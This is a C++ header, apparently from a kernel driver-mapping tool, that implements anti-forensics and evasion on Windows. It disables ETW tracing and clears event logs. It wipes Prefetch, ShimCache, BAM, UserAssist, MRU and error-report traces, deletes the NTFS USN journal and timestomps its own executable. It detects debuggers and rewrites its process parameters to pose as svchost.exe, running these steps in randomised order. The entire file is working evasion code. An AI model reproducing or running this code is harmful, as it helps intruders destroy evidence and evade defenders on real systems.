#pragma once

#include <Windows.h>
#include <string>
#include <iostream>
#include <filesystem>
#include <functional>
#include <evntrace.h>
#include <winevt.h>
#include <winioctl.h>
#include <shlobj.h>

#include "utils.hpp"

#pragma comment(lib, "wevtapi.lib")
#pragma comment(lib, "Advapi32.lib")

namespace trace_cleaner {

inline bool EnablePrivilege(const wchar_t* privName) {
    HANDLE hToken = NULL;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken))
        return false;

    LUID luid;
    if (!LookupPrivilegeValueW(NULL, privName, &luid)) {
        CloseHandle(hToken);
        return false;
    }

    TOKEN_PRIVILEGES tp{};
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

    BOOL ok = AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL);
    CloseHandle(hToken);
    return ok && GetLastError() == ERROR_SUCCESS;
}

inline bool DisableEtwSession() {
    BOOL dbgOk  = EnablePrivilege(L"SeDebugPrivilege");
    BOOL profOk = EnablePrivilege(L"SeSystemProfilePrivilege");
    BOOL audOk  = EnablePrivilege(L"SeAuditPrivilege");
    if (!dbgOk && !profOk && !audOk)
        kdmLog(L"[!] Could not enable ETW privileges (need admin)");

    const wchar_t* sessions[] = { L"DiagLog" };
    const int sessionCount = 1;
    int stoppedCount = 0, notFoundCount = 0, deniedCount = 0;

    for (int i = 0; i < sessionCount; i++) {
        BYTE buffer[sizeof(EVENT_TRACE_PROPERTIES) + 1024]{};
        auto pProps = (PEVENT_TRACE_PROPERTIES)buffer;
        pProps->Wnode.BufferSize = sizeof(buffer);
        pProps->LoggerNameOffset = sizeof(EVENT_TRACE_PROPERTIES);

        ULONG status = ControlTraceW(0, sessions[i], pProps, EVENT_TRACE_CONTROL_STOP);
        if (status == ERROR_SUCCESS || status == ERROR_MORE_DATA) ++stoppedCount;
        else if (status == ERROR_WMI_INSTANCE_NOT_FOUND) ++notFoundCount;
        else if (status == ERROR_ACCESS_DENIED) ++deniedCount;
    }

    if (stoppedCount > 0) kdmLog(L"[+] Stopped " << stoppedCount << L" ETW sessions");
    else if (deniedCount > 0) kdmLog(L"[!] Access denied for " << deniedCount << L" ETW sessions (Secure ETW) - leaving logs intact");
    else kdmLog(L"[*] No active ETW sessions to stop");

    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (hNtdll) {
        typedef LONG NTSTATUS;
        typedef NTSTATUS(NTAPI* pNtSetInformationProcess)(HANDLE, ULONG, PVOID, ULONG);
        auto pNtSetInfo = (pNtSetInformationProcess)GetProcAddress(hNtdll, "NtSetInformationProcess");
        if (pNtSetInfo) {
            ULONG enableLogging = 0;
            LONG ntStatus = pNtSetInfo(GetCurrentProcess(), 0x42, &enableLogging, sizeof(enableLogging));
            if (ntStatus >= 0) kdmLog(L"[+] Process ETW logging disabled");
            else if ((ULONG)ntStatus == 0xC0000004UL) kdmLog(L"[*] Process ETW logging unsupported on this build");
        }
    }

    for (int i = 0; i < sessionCount; i++) {
        BYTE buffer[sizeof(EVENT_TRACE_PROPERTIES) + 1024]{};
        auto pProps = (PEVENT_TRACE_PROPERTIES)buffer;
        pProps->Wnode.BufferSize = sizeof(buffer);
        pProps->LoggerNameOffset = sizeof(EVENT_TRACE_PROPERTIES);
        ControlTraceW(0, sessions[i], pProps, EVENT_TRACE_CONTROL_FLUSH);
    }

    return (stoppedCount > 0 || deniedCount > 0);
}

inline void RestartEtwSession() {
    // intentionally a no-op: DisableEtwSession only stops the transient DiagLog
    // session and the process-local logging flag. Starting a reserved session name
    // breaks the EventLog service until reboot.
}

inline bool ClearEventLogs() {
    const wchar_t* channels[] = {
        L"Microsoft-Windows-Kernel-PnP/Configuration",
        L"Microsoft-Windows-DriverFrameworks-UserMode/Operational",
    };

    bool allOk = true;
    for (const auto& channel : channels) {
        if (!EvtClearLog(NULL, channel, NULL, 0)) {
            DWORD err = GetLastError();
            if (err != ERROR_ACCESS_DENIED) allOk = false;
        }
    }
    return allOk;
}

inline bool CleanPrefetchFiles(const std::wstring& mapperName) {
    std::wstring prefetchPath = L"C:\\Windows\\Prefetch";
    std::error_code ec;
    if (!std::filesystem::exists(prefetchPath, ec)) return true;

    std::wstring upperName = mapperName;
    for (auto& c : upperName) c = towupper(c);

    try {
        for (const auto& entry : std::filesystem::directory_iterator(prefetchPath)) {
            if (!entry.is_regular_file()) continue;
            std::wstring filename = entry.path().filename().wstring();
            std::wstring upperFile = filename;
            for (auto& c : upperFile) c = towupper(c);

            if (upperFile.find(upperName) != std::wstring::npos) {
                HANDLE hFile = CreateFileW(entry.path().c_str(), GENERIC_WRITE, 0, NULL,
                                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
                if (hFile != INVALID_HANDLE_VALUE) {
                    BYTE junk[4096];
                    for (size_t i = 0; i < sizeof(junk); i++) junk[i] = (BYTE)(rand() % 256);
                    DWORD written = 0;
                    WriteFile(hFile, junk, sizeof(junk), &written, NULL);
                    CloseHandle(hFile);
                }
                DeleteFileW(entry.path().c_str());
            }
        }
    } catch (...) { return false; }
    return true;
}

inline bool CleanShimCache(const std::wstring&) {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
        L"SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache",
        0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, L"AppCompatCache");
        RegCloseKey(hKey);
        kdmLog(L"[+] ShimCache cleared");
        return true;
    }
    return false;
}

inline bool CleanBamDam(const std::wstring& exePath) {
    HKEY hBam;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services\\bam\\State\\UserSettings",
                      0, KEY_READ | KEY_WRITE, &hBam) != ERROR_SUCCESS) {
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services\\bam\\UserSettings",
                          0, KEY_READ | KEY_WRITE, &hBam) != ERROR_SUCCESS)
            return false;
    }

    DWORD subKeyCount = 0;
    RegQueryInfoKeyW(hBam, NULL, NULL, NULL, &subKeyCount, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    for (DWORD i = 0; i < subKeyCount; i++) {
        wchar_t subKeyName[256]{};
        DWORD nameLen = 256;
        if (RegEnumKeyExW(hBam, i, subKeyName, &nameLen, NULL, NULL, NULL, NULL) == ERROR_SUCCESS) {
            HKEY hSid;
            if (RegOpenKeyExW(hBam, subKeyName, 0, KEY_SET_VALUE | KEY_QUERY_VALUE, &hSid) == ERROR_SUCCESS) {
                RegDeleteValueW(hSid, exePath.c_str());
                RegCloseKey(hSid);
            }
        }
    }
    RegCloseKey(hBam);
    return true;
}

inline bool CleanUsnJournal(const std::wstring&) {
    HANDLE hVol = CreateFileW(L"\\\\.\\C:", GENERIC_READ | GENERIC_WRITE,
                              FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, 0, NULL);
    if (hVol == INVALID_HANDLE_VALUE) return false;

    DWORD br = 0;
    USN_JOURNAL_DATA_V0 ujd{};
    DELETE_USN_JOURNAL_DATA dujd{};

    if (DeviceIoControl(hVol, FSCTL_QUERY_USN_JOURNAL, NULL, 0, &ujd, sizeof(ujd), &br, NULL)) {
        dujd.UsnJournalID = ujd.UsnJournalID;
        dujd.DeleteFlags = USN_DELETE_FLAG_DELETE;
        DeviceIoControl(hVol, FSCTL_DELETE_USN_JOURNAL, &dujd, sizeof(dujd), NULL, 0, &br, NULL);
    }

    CloseHandle(hVol);
    kdmLog(L"[+] USN journal cleared");
    return true;
}

inline bool StompTimestamps(const std::wstring& filePath) {
    HANDLE hFile = CreateFileW(filePath.c_str(), FILE_WRITE_ATTRIBUTES,
                               FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return false;

    FILETIME ft{};
    SYSTEMTIME st{};
    st.wYear = 2022; st.wMonth = 6; st.wDay = 15;
    st.wHour = 3; st.wMinute = 22; st.wSecond = 41; st.wMilliseconds = 0;
    SystemTimeToFileTime(&st, &ft);

    SetFileTime(hFile, &ft, &ft, &ft);
    CloseHandle(hFile);
    return true;
}

inline void ScrubProcessMemory(void* driverData, size_t driverSize) {
    if (driverData && driverSize > 0) SecureZeroMemory(driverData, driverSize);
}

inline void ClearConsoleBuffer() {
    HANDLE hConsole = GetStdHandle(STD_OUTPUT_HANDLE);
    if (hConsole == INVALID_HANDLE_VALUE) return;

    CONSOLE_SCREEN_BUFFER_INFO csbi{};
    if (!GetConsoleScreenBufferInfo(hConsole, &csbi)) return;

    COORD coord{ 0, 0 };
    DWORD consoleSize = csbi.dwSize.X * csbi.dwSize.Y;
    DWORD written = 0;
    FillConsoleOutputCharacterW(hConsole, L' ', consoleSize, coord, &written);
    FillConsoleOutputAttribute(hConsole, csbi.wAttributes, consoleSize, coord, &written);
    SetConsoleCursorPosition(hConsole, coord);

    DWORD mode = 0;
    GetConsoleMode(hConsole, &mode);
    SetConsoleMode(hConsole, mode | ENABLE_VIRTUAL_TERMINAL_PROCESSING);
    DWORD dummy = 0;
    WriteConsoleW(hConsole, L"\x1b[2J\x1b[3J\x1b[H", 12, &dummy, NULL);
    SetConsoleMode(hConsole, mode);
}

inline bool CheckDebugger() {
    if (IsDebuggerPresent()) return true;

    BOOL remoteDebug = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remoteDebug);
    if (remoteDebug) return true;

    CONTEXT ctx{};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (GetThreadContext(GetCurrentThread(), &ctx)) {
        if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3) return true;
    }

#ifdef _WIN64
    DWORD64 ntGlobalFlag = *(DWORD64*)((BYTE*)NtCurrentTeb() + 0xBC);
#else
    DWORD ntGlobalFlag = *(DWORD*)((BYTE*)NtCurrentTeb() + 0x68);
#endif
    if ((ntGlobalFlag & 0x70) != 0) return true;

    return false;
}

inline void MasqueradeProcess() {
    struct _RTL_USER_PROCESS_PARAMETERS {
        ULONG MaximumLength;
        ULONG Length;
        ULONG Flags;
        ULONG DebugFlags;
        PVOID ConsoleHandle;
        ULONG ConsoleFlags;
        PVOID StandardInput;
        PVOID StandardOutput;
        PVOID StandardError;
        UNICODE_STRING CurrentDirectoryPath;
        PVOID CurrentDirectoryHandle;
        UNICODE_STRING DllPath;
        UNICODE_STRING ImagePathName;
        UNICODE_STRING CommandLine;
        PVOID Environment;
    };

#ifdef _WIN64
    BYTE* peb = *(BYTE**)((BYTE*)NtCurrentTeb() + 0x60);
    auto params = *( _RTL_USER_PROCESS_PARAMETERS**)(peb + 0x20);
#else
    BYTE* peb = *(BYTE**)((BYTE*)NtCurrentTeb() + 0x40);
    auto params = *( _RTL_USER_PROCESS_PARAMETERS**)(peb + 0x10);
#endif
    if (!params) return;

    wchar_t fakePath[] = L"C:\\Windows\\System32\\svchost.exe";
    if (params->ImagePathName.Buffer && params->ImagePathName.MaximumLength >= sizeof(fakePath)) {
        RtlMoveMemory(params->ImagePathName.Buffer, fakePath, sizeof(fakePath));
        params->ImagePathName.Length = (USHORT)(sizeof(fakePath) - sizeof(wchar_t));
    }

    wchar_t fakeCmd[] = L"C:\\Windows\\System32\\svchost.exe -k DcomLaunch -p";
    if (params->CommandLine.Buffer && params->CommandLine.MaximumLength >= sizeof(fakeCmd)) {
        RtlMoveMemory(params->CommandLine.Buffer, fakeCmd, sizeof(fakeCmd));
        params->CommandLine.Length = (USHORT)(sizeof(fakeCmd) - sizeof(wchar_t));
    }

    SetConsoleTitleW(L"C:\\Windows\\System32\\svchost.exe");
}

inline std::wstring ObfuscateDriverPath(const std::wstring& driverName) {
    wchar_t progData[MAX_PATH]{};
    GetEnvironmentVariableW(L"PROGRAMDATA", progData, MAX_PATH);

    std::wstring randomDir;
    for (int i = 0; i < 16; i++) randomDir += (wchar_t)(L'a' + (rand() % 26));

    std::wstring deepPath = std::wstring(progData) + L"\\Microsoft\\Windows\\WER\\Temp\\" + randomDir;
    CreateDirectoryW(deepPath.c_str(), NULL);

    return deepPath + L"\\" + driverName;
}

inline bool VerifyRegistryClean(const std::wstring& serviceName) {
    std::wstring path = L"SYSTEM\\CurrentControlSet\\Services\\" + serviceName;

    for (int attempt = 0; attempt < 5; attempt++) {
        HKEY key = nullptr;
        LSTATUS st = RegOpenKeyExW(HKEY_LOCAL_MACHINE, path.c_str(), 0, KEY_READ, &key);
        if (st == ERROR_FILE_NOT_FOUND) return true;
        if (st == ERROR_SUCCESS) {
            RegCloseKey(key);
            RegDeleteTreeW(HKEY_LOCAL_MACHINE, path.c_str());
            Sleep(100);
            continue;
        }
        Sleep(100);
    }

    kdmLog(L"[!] WARNING: Service registry key persists after 5 attempts!");
    return false;
}

inline bool ClearRunMru() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU",
                      0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS) {
        RegDeleteTreeW(hKey, NULL);
        RegCloseKey(hKey);
        return true;
    }
    return false;
}

inline bool ClearTypedPaths() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\TypedPaths",
                      0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS) {
        RegDeleteTreeW(hKey, NULL);
        RegCloseKey(hKey);
        return true;
    }
    return false;
}

inline bool ClearRecentDocs() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs",
                      0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS) {
        RegDeleteTreeW(hKey, NULL);
        RegCloseKey(hKey);
    }
    SHAddToRecentDocs(SHARD_PATH, NULL);
    return true;
}

inline bool ClearUserAssist() {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist",
                      0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS) {
        RegDeleteTreeW(hKey, NULL);
        RegCloseKey(hKey);
        return true;
    }
    return false;
}

inline bool ClearWindowsErrorReporting(const std::wstring& exeName) {
    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows\\Windows Error Reporting\\LocalDumps",
                      0, KEY_ALL_ACCESS, &hKey) == ERROR_SUCCESS) {
        RegDeleteValueW(hKey, exeName.c_str());
        RegCloseKey(hKey);
    }

    try {
        wchar_t local[MAX_PATH]{};
        if (GetEnvironmentVariableW(L"LOCALAPPDATA", local, MAX_PATH)) {
            std::filesystem::path archive = std::filesystem::path(local) / L"Microsoft" / L"Windows" /
                                            L"WER" / L"ReportArchive";
            std::error_code ec;
            if (std::filesystem::exists(archive, ec)) {
                std::wstring upperExe = exeName;
                for (auto& c : upperExe) c = towupper(c);
                for (const auto& entry : std::filesystem::directory_iterator(archive)) {
                    std::wstring name = entry.path().filename().wstring();
                    for (auto& c : name) c = towupper(c);
                    if (name.find(upperExe) != std::wstring::npos)
                        DeleteFileW(entry.path().c_str());
                }
            }
        }
    } catch (...) { }

    return true;
}

inline bool FullClean(const std::wstring& serviceName, const std::wstring& driverPath,
                      void* rawDriverData, size_t rawDriverSize) {
    bool ok = true;

    wchar_t selfPath[MAX_PATH]{};
    GetModuleFileNameW(NULL, selfPath, MAX_PATH);
    std::wstring selfName = std::filesystem::path(selfPath).stem().wstring();
    std::wstring drvName = std::filesystem::path(driverPath).stem().wstring();

    auto opRegistry     = [&]() -> bool { Sleep(rand() % 50 + 10); return VerifyRegistryClean(serviceName); };
    auto opEventLogs    = [&]() -> bool { Sleep(rand() % 50 + 10); return ClearEventLogs(); };
    auto opEtwRestart   = [&]() -> bool { Sleep(rand() % 50 + 10); RestartEtwSession(); return true; };
    auto opPrefetchSelf = [&]() -> bool { Sleep(rand() % 50 + 10); return CleanPrefetchFiles(selfName); };
    auto opPrefetchDrv  = [&]() -> bool { Sleep(rand() % 50 + 10); return CleanPrefetchFiles(drvName); };
    auto opShimCache    = [&]() -> bool { Sleep(rand() % 50 + 10); return CleanShimCache(selfPath); };
    auto opBamDam       = [&]() -> bool { Sleep(rand() % 50 + 10); return CleanBamDam(selfPath); };
    auto opMemoryScrub  = [&]() -> bool { Sleep(rand() % 50 + 10); ScrubProcessMemory(rawDriverData, rawDriverSize); return true; };
    auto opUsn          = [&]() -> bool { Sleep(rand() % 50 + 10); return CleanUsnJournal(selfPath); };
    auto opStomp        = [&]() -> bool { Sleep(rand() % 50 + 10); return StompTimestamps(selfPath); };

    struct CleanOp { std::function<bool()> fn; bool critical; };
    CleanOp ops[] = {
        { opRegistry,     true  },
        { opEventLogs,    false },
        { opEtwRestart,   false },
        { opPrefetchSelf, false },
        { opPrefetchDrv,  false },
        { opShimCache,    false },
        { opBamDam,       false },
        { opMemoryScrub,  true  },
        { opUsn,          false },
        { opStomp,        false },
    };
    const int opCount = (int)(sizeof(ops) / sizeof(ops[0]));

    for (int i = opCount - 1; i > 0; i--) {
        int j = rand() % (i + 1);
        std::swap(ops[i], ops[j]);
    }

    for (int i = 0; i < opCount; i++) {
        bool r = false;
        try { r = ops[i].fn(); } catch (...) { r = false; }
        if (!r && ops[i].critical) ok = false;
    }

    return ok;
}

}
